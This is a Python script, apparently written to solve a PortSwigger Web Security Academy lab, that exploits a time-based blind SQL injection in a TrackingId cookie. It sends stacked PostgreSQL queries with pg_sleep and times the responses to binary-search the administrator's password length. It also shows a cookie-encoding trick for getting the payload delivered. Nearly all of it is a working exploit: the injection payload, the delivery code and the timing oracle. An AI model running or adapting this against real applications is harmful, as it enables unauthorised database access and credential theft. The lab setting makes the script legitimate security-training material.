#!/usr/bin/env python3
"""
Time Delay Blind SQL Injection - Password Length Finder
PortSwigger Web Security Academy - Blind SQL injection with time delays

PostgreSQL payload (TrackingId cookie):
  ';SELECT CASE WHEN (username='administrator' AND LENGTH(password)>N)
               THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
True  → response time >= SLEEP_THRESHOLD  (pg_sleep triggered)
False → response time <  SLEEP_THRESHOLD  (no delay)
"""

import re
import time
import requests
from urllib.parse import quote

TARGET_URL   = "https://<LAB-ID>.web-security-academy.net"
SESSION      = "<your-session-cookie>"
TRACKING_ID  = "<your-tracking-id>"

SLEEP_SECS       = 10       # pg_sleep seconds when condition is TRUE
SLEEP_THRESHOLD  = 7        # seconds to consider a delayed response
REQUEST_TIMEOUT  = 30       # hard timeout per request

# ---------- helpers ----------

def get_csrf(session: requests.Session) -> str:
    resp = session.get(
        f"{TARGET_URL}/login",
        headers={"Cookie": f"session={SESSION}"},
        timeout=REQUEST_TIMEOUT,
    )
    m = re.search(r'name="csrf"\s+value="([^"]+)"', resp.text)
    if not m:
        raise RuntimeError("CSRF token not found")
    return m.group(1)

def inject(session: requests.Session, n: int, operator: str = ">") -> bool:
    """
    Sends the time-delay payload testing: LENGTH(password) <operator> <n>
    Returns True when the condition holds (response delayed >= SLEEP_THRESHOLD).

    The Cookie header is built manually because requests does NOT URL-encode
    cookie values — a raw ';' in the value breaks the header and the payload
    never reaches the server. We encode ';' as %3B and ' ' as %20.
    """
    condition = f"username='administrator' AND LENGTH(password){operator}{n}"
    raw_payload = (
        f"{TRACKING_ID}'"
        f";SELECT CASE WHEN ({condition})"
        f" THEN pg_sleep({SLEEP_SECS}) ELSE pg_sleep(0) END FROM users--"
    )
    # URL-encode everything except unreserved chars + SQL-safe punctuation.
    # Critical: ';' → '%3B' so it doesn't split the Cookie header.
    encoded_payload = quote(raw_payload, safe="abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-._~'()=<>*")
    cookie_header = f"TrackingId={encoded_payload}; session={SESSION}"

    csrf = get_csrf(session)
    data = {"csrf": csrf, "username": "administrator", "password": "x"}

    t0 = time.time()
    session.post(
        f"{TARGET_URL}/login",
        headers={"Cookie": cookie_header},
        data=data,
        allow_redirects=False,
        timeout=REQUEST_TIMEOUT,
    )
    elapsed = time.time() - t0
    delayed = elapsed >= SLEEP_THRESHOLD
    print(f"    LENGTH(password){operator}{n:>2}  →  {elapsed:.2f}s  {'[DELAY]' if delayed else ''}")
    return delayed

# ---------- length finder ----------

def get_length(session: requests.Session, max_len: int = 50) -> int:
    print("[*] Determining password length via binary search...\n")
    lo, hi = 1, max_len

    while lo <= hi:
        mid = (lo + hi) // 2
        if inject(session, mid, ">"):
            lo = mid + 1
        else:
            hi = mid - 1

    # Confirm exact match
    candidate = lo
    print(f"\n[*] Confirming LENGTH(password)={candidate}...")
    if inject(session, candidate, "="):
        print(f"\n[+] Password length = {candidate}")
        return candidate

    # Fallback: linear scan around the estimate
    print("[!] Exact match uncertain, scanning ±2...")
    for v in range(max(1, candidate - 2), candidate + 3):
        if inject(session, v, "="):
            print(f"\n[+] Password length = {v}")
            return v

    print(f"[-] Could not confirm exact length, best estimate: {candidate}")
    return candidate

# ---------- main ----------

def main():
    session = requests.Session()
    session.headers.update({
        "User-Agent": (
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36"
        ),
        "Accept": "text/html,application/xhtml+xml",
    })

    length = get_length(session)

    print(f"\n{'='*40}")
    print(f"[+] Administrator password length: {length}")
    print(f"{'='*40}")

if __name__ == "__main__":
    main()
